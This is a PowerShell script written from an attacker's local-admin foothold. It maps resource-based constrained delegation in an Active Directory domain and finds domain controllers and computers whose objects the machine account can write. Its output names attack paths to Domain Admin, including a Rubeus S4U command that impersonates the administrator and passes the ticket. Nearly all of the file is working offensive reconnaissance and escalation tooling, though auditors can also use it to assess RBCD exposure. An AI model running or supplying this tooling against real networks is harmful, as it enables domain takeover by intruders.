# RBCD Re-Check - Local Admin / Machine Account Perspective
# Now that we're admin, check what the MACHINE ACCOUNT can do
# Decodes existing RBCD configurations to find attack paths
#
# Requires elevated PowerShell
# Output: screen + C:\Users\Public\rbcd-admin-out.txt

$outfile = "C:\Users\Public\rbcd-admin-out.txt"
$o = ""
function w($s) { $global:o += $s + "`r`n"; Write-Host $s }

w "============================================"
w " RBCD RE-CHECK (ADMIN) - $(Get-Date)"
w " Host: $env:COMPUTERNAME | User: $env:USERNAME"
w "============================================"
w ""

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    w "[!] NOT RUNNING AS ADMIN"
    $o | Out-File -FilePath $outfile -Encoding UTF8
    return
}
w "[+] Running elevated"
w ""

$rootDSE = [ADSI]"LDAP://RootDSE"
$defaultNC = $rootDSE.defaultNamingContext

# ===========================================
# STEP 1 - CHECK IMPERSONATION PRIVILEGES
# ===========================================
w "[*] STEP 1 - IMPERSONATION PRIVILEGES"
w ("-" * 60)

$privs = whoami /priv 2>&1 | Out-String
$found = @()
@("SeImpersonatePrivilege","SeAssignPrimaryTokenPrivilege") | ForEach-Object {
    if ($privs -match $_) { $found += $_ }
}
if ($found.Count -gt 0) {
    w "[PASS] $($found -join ', ')"
    w "[+] Can impersonate the machine account via potato/token attacks"
} else {
    w "[FAIL] No impersonation privileges"
}
w ""

# ===========================================
# STEP 2 - DECODE RBCD ON OUR OWN MACHINE
# ===========================================
w "[*] STEP 2 - WHO CAN DELEGATE TO US? (RBCD on $env:COMPUTERNAME)"
w ("-" * 60)
w "Decoding msDS-AllowedToActOnBehalfOfOtherIdentity..."
w ""

$compSearcher = [adsisearcher]"(&(objectCategory=computer)(cn=$env:COMPUTERNAME))"
$compSearcher.SecurityMasks = [System.DirectoryServices.SecurityMasks]::Dacl
$compSearcher.PropertiesToLoad.AddRange(@(
    "distinguishedname",
    "msds-allowedtoactonbehalfofotheridentity",
    "objectsid"
))
$compResult = $compSearcher.FindOne()

if ($compResult) {
    $rbcdBlob = $compResult.Properties["msds-allowedtoactonbehalfofotheridentity"]

    if ($rbcdBlob) {
        w "[+] RBCD IS SET on $env:COMPUTERNAME"
        w "[+] Decoding the security descriptor to see who is trusted..."
        w ""

        try {
            $descriptor = New-Object Security.AccessControl.RawSecurityDescriptor($rbcdBlob[0], 0)

            foreach ($ace in $descriptor.DiscretionaryAcl) {
                $sid = $ace.SecurityIdentifier.Value

                # Resolve SID to name
                $sidObj = New-Object System.Security.Principal.SecurityIdentifier($sid)
                try {
                    $account = $sidObj.Translate([System.Security.Principal.NTAccount]).Value
                } catch {
                    $account = $sid
                }

                w "[+] TRUSTED PRINCIPAL: $account (SID: $sid)"
                w "    AccessMask: $($ace.AccessMask) | AceType: $($ace.AceType)"
                w ""

                # Look up this account's details
                if ($sid -match "S-1-5-21") {
                    $sidSearcher = [adsisearcher]"(objectSid=$sid)"
                    $sidSearcher.PropertiesToLoad.AddRange(@("samaccountname","objectclass","serviceprincipalname","memberof","dnshostname"))
                    $sidResult = $sidSearcher.FindOne()
                    if ($sidResult) {
                        $objClass = $sidResult.Properties["objectclass"]
                        $samName = $sidResult.Properties["samaccountname"]
                        $spns = $sidResult.Properties["serviceprincipalname"]
                        $memberOf = $sidResult.Properties["memberof"]
                        $dnsHost = $sidResult.Properties["dnshostname"]

                        w "    Account    : $samName"
                        w "    Type       : $($objClass -join ', ')"
                        if ($dnsHost) { w "    DNS        : $dnsHost" }
                        if ($spns)    { w "    SPNs       : $($spns -join ', ')" }
                        if ($memberOf) {
                            w "    MemberOf   :"
                            $memberOf | ForEach-Object { w "      $_" }
                        }
                        w ""
                    }
                }
            }
        } catch {
            w "[!] Failed to decode descriptor: $($_.Exception.Message)"

            # Fallback: try to read raw bytes
            w "[*] Raw blob (hex):"
            $hexBytes = [BitConverter]::ToString($rbcdBlob[0]) -replace '-', ' '
            w "    $hexBytes"
        }
    } else {
        w "[-] RBCD is not set on $env:COMPUTERNAME"
    }
} else {
    w "[!] Could not find $env:COMPUTERNAME in AD"
}
w ""

# ===========================================
# STEP 3 - MACHINE ACCOUNT'S AD PERMISSIONS
# ===========================================
w "[*] STEP 3 - WHAT CAN OUR MACHINE ACCOUNT WRITE?"
w ("-" * 60)
w "Checking if $env:COMPUTERNAME$ has write access on other computer objects..."
w "(GenericWrite/GenericAll/WriteProperty on msDS-AllowedToActOnBehalfOfOtherIdentity)"
w ""

# Get our machine SID
$ourSID = ""
if ($compResult) {
    $ourSID = (New-Object System.Security.Principal.SecurityIdentifier($compResult.Properties["objectsid"][0], 0)).Value
    w "[*] Our machine SID: $ourSID"
    w ""
}

# RBCD write GUID: 3f78c3e5-f79a-46bd-a0b8-9d18116ddc79 (msDS-AllowedToActOnBehalfOfOtherIdentity)
$rbcdAttrGUID = "3f78c3e5-f79a-46bd-a0b8-9d18116ddc79"

# Check DCs first (high value targets)
w "[*] Checking Domain Controllers..."
$dcSearcher = [adsisearcher]"(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))"
$dcSearcher.SecurityMasks = [System.DirectoryServices.SecurityMasks]::Dacl
$dcSearcher.PropertiesToLoad.AddRange(@("name","dnshostname","ntsecuritydescriptor"))
$dcResults = $dcSearcher.FindAll()

$writableTargets = @()

foreach ($dc in $dcResults) {
    $dcName = [string]$dc.Properties["name"]
    try {
        $dcDE = $dc.GetDirectoryEntry()
        $acl = $dcDE.ObjectSecurity

        foreach ($ace in $acl.Access) {
            $identity = $ace.IdentityReference.Value

            # Check if our machine account or a group we're in has write
            $isUs = ($identity -match "$env:COMPUTERNAME\$" -or
                     $identity -match "Domain Computers" -or
                     $identity -match "Authenticated Users" -or
                     $identity -match "Everyone")

            $canWriteRBCD = ($ace.ActiveDirectoryRights -match "GenericAll" -or
                             $ace.ActiveDirectoryRights -match "GenericWrite" -or
                             ($ace.ActiveDirectoryRights -match "WriteProperty" -and
                              ($ace.ObjectType -eq [guid]$rbcdAttrGUID -or
                               $ace.ObjectType -eq [guid]::Empty)))

            if ($isUs -and $canWriteRBCD -and $ace.AccessControlType -eq "Allow") {
                $writableTargets += @{
                    Name = $dcName
                    Identity = $identity
                    Rights = $ace.ActiveDirectoryRights.ToString()
                    Type = "DC"
                }
            }
        }
    } catch {}
}

# Check a sample of regular computers
w "[*] Checking sample of domain computers..."
$sampleSearcher = [adsisearcher]"(&(objectCategory=computer)(!(userAccountControl:1.2.840.113556.1.4.803:=8192)))"
$sampleSearcher.SecurityMasks = [System.DirectoryServices.SecurityMasks]::Dacl
$sampleSearcher.PageSize = 100
$sampleSearcher.SizeLimit = 100
$sampleSearcher.PropertiesToLoad.AddRange(@("name","ntsecuritydescriptor"))
$sampleResults = $sampleSearcher.FindAll()

foreach ($comp in $sampleResults) {
    $compName = [string]$comp.Properties["name"]
    try {
        $compDE = $comp.GetDirectoryEntry()
        $acl = $compDE.ObjectSecurity

        foreach ($ace in $acl.Access) {
            $identity = $ace.IdentityReference.Value

            $isUs = ($identity -match "$env:COMPUTERNAME\$" -or
                     $identity -match "Domain Computers" -or
                     $identity -match "Authenticated Users" -or
                     $identity -match "Everyone")

            $canWriteRBCD = ($ace.ActiveDirectoryRights -match "GenericAll" -or
                             $ace.ActiveDirectoryRights -match "GenericWrite" -or
                             ($ace.ActiveDirectoryRights -match "WriteProperty" -and
                              ($ace.ObjectType -eq [guid]$rbcdAttrGUID -or
                               $ace.ObjectType -eq [guid]::Empty)))

            if ($isUs -and $canWriteRBCD -and $ace.AccessControlType -eq "Allow") {
                $writableTargets += @{
                    Name = $compName
                    Identity = $identity
                    Rights = $ace.ActiveDirectoryRights.ToString()
                    Type = "Computer"
                }
            }
        }
    } catch {}
}

if ($writableTargets.Count -gt 0) {
    w ""
    w "[PASS] WRITABLE TARGETS FOUND FOR RBCD!"
    foreach ($t in $writableTargets) {
        w "  [$($t.Type)] $($t.Name) - $($t.Identity) has $($t.Rights)"
    }
    w ""
    w "[+] ATTACK PATH:"
    w "    1. As local admin, impersonate the machine account"
    w "    2. Use machine account to set RBCD on target:"
    w "       Set msDS-AllowedToActOnBehalfOfOtherIdentity on target"
    w "       to trust our machine ($env:COMPUTERNAME$)"
    w "    3. Request service ticket via S4U2Self + S4U2Proxy"
    w "    4. Access target as any user (e.g., Domain Admin)"
} else {
    w "[INFO] No writable targets found in sample"
    w "[INFO] Machine account doesn't appear to have direct write"
    w "[INFO] on other computer objects"
}
w ""

# ===========================================
# STEP 4 - DECODE RBCD ON ALL MACHINES (WHO TRUSTS WHO)
# ===========================================
w "[*] STEP 4 - DOMAIN-WIDE RBCD MAPPING"
w ("-" * 60)
w "Decoding RBCD on all machines that have it set..."
w "(Finding machines that trust accounts YOU might control)"
w ""

$allRBCD = [adsisearcher]"(&(objectCategory=computer)(msDS-AllowedToActOnBehalfOfOtherIdentity=*))"
$allRBCD.PageSize = 1000
$allRBCD.PropertiesToLoad.AddRange(@("name","dnshostname","msds-allowedtoactonbehalfofotheridentity"))
$allRBCDResults = $allRBCD.FindAll()

$rbcdMap = @()
$trustsUs = @()

foreach ($r in $allRBCDResults) {
    $rName = [string]$r.Properties["name"]
    $rDNS = [string]$r.Properties["dnshostname"]
    $rBlob = $r.Properties["msds-allowedtoactonbehalfofotheridentity"]

    if (!$rBlob) { continue }

    try {
        $desc = New-Object Security.AccessControl.RawSecurityDescriptor($rBlob[0], 0)

        foreach ($ace in $desc.DiscretionaryAcl) {
            $sid = $ace.SecurityIdentifier.Value

            $sidObj = New-Object System.Security.Principal.SecurityIdentifier($sid)
            try {
                $account = $sidObj.Translate([System.Security.Principal.NTAccount]).Value
            } catch {
                $account = $sid
            }

            $rbcdMap += @{
                Target = $rName
                TargetDNS = $rDNS
                TrustedBy = $account
                TrustedSID = $sid
            }

            # Check if this trusts US (our machine account)
            if ($sid -eq $ourSID -or $account -match $env:COMPUTERNAME) {
                $trustsUs += @{
                    Target = $rName
                    TargetDNS = $rDNS
                }
            }
        }
    } catch {}
}

w "[+] Decoded RBCD on $($allRBCDResults.Count) machines"
w ""

# Show machines that trust US
if ($trustsUs.Count -gt 0) {
    w "[PASS] MACHINES THAT TRUST OUR MACHINE ACCOUNT:"
    foreach ($t in $trustsUs) {
        w "  $($t.Target) ($($t.TargetDNS))"
    }
    w ""
    w "[+] You can S4U2Proxy to these machines as ANY user!"
    w "[+] Use Rubeus: Rubeus.exe s4u /impersonateuser:administrator"
    w "[+]             /msdsspn:cifs/$($trustsUs[0].TargetDNS)"
    w "[+]             /self /ptt"
} else {
    w "[INFO] No machines explicitly trust our machine account"
}
w ""

# Show unique trusted principals (might be accounts we can compromise)
$uniqueTrusted = $rbcdMap | ForEach-Object { $_.TrustedBy } | Sort-Object -Unique
w "[*] All principals trusted via RBCD across the domain:"
foreach ($ut in $uniqueTrusted) {
    $targetCount = ($rbcdMap | Where-Object { $_.TrustedBy -eq $ut }).Count
    w "  $ut -> trusted by $targetCount machine(s)"
}
w ""

# ===========================================
# STEP 5 - CREATOR/OWNER CHECK
# ===========================================
w "[*] STEP 5 - WHO CREATED OUR MACHINE OBJECT?"
w ("-" * 60)
w "The creator of a machine object has implicit write rights..."
w ""

if ($compResult) {
    try {
        $compDE = $compResult.GetDirectoryEntry()
        $owner = $compDE.ObjectSecurity.Owner
        w "[*] Owner of $env:COMPUTERNAME object: $owner"

        if ($owner -match $env:USERNAME -or $owner -match "Domain Users" -or
            $owner -match "Authenticated Users") {
            w "[PASS] YOU OWN THIS MACHINE OBJECT - you have implicit full control!"
        }
    } catch {
        w "[!] Could not check ownership"
    }
}
w ""

# ===========================================
# STEP 6 - MAQ RE-CHECK (MACHINE ACCOUNT PERSPECTIVE)
# ===========================================
w "[*] STEP 6 - CAN MACHINE ACCOUNT CREATE CHILD OBJECTS?"
w ("-" * 60)

$domSearcher = [adsisearcher]"(objectClass=domain)"
$domResult = $domSearcher.FindOne()
if ($domResult) {
    $quota = $domResult.Properties["ms-ds-machineaccountquota"]
    w "[*] MachineAccountQuota: $quota"

    if ($quota -gt 0) {
        w "[PASS] MAQ > 0 - machine account could create additional machine accounts"
    } else {
        w "[INFO] MAQ = 0 - but as admin you control the existing machine account ($env:COMPUTERNAME$)"
        w "[INFO] You don't NEED to create one - you ARE one"
    }
}
w ""

# --- SUMMARY ---
w "============================================"
w " RBCD ATTACK PATHS SUMMARY"
w "============================================"
w ""
w " As local admin you control: $env:COMPUTERNAME$ (machine account)"
w " Machine SID: $ourSID"
w ""

if ($trustsUs.Count -gt 0) {
    w " [CRITICAL] $($trustsUs.Count) machine(s) already trust us via RBCD!"
    w " -> S4U2Proxy to those machines as Domain Admin is possible"
}

if ($writableTargets.Count -gt 0) {
    w " [CRITICAL] $($writableTargets.Count) machine(s) where we can SET RBCD!"
    w " -> Configure them to trust us, then S4U2Proxy"
}

w ""
w " RBCD attack chain (if targets found):"
w "   1. You are local admin -> you control $env:COMPUTERNAME$"
w "   2. Machine has TGT (confirmed in Kerberos enum)"
w "   3. Set RBCD on target OR target already trusts us"
w "   4. S4U2Self to get ticket as admin to ourselves"
w "   5. S4U2Proxy to forward that ticket to target service"
w "   6. Access target as Domain Admin"
w ""
w "============================================"
w " DONE - $(Get-Date)"
w "============================================"

$o | Out-File -FilePath $outfile -Encoding UTF8
Write-Host "[+] Saved to $outfile"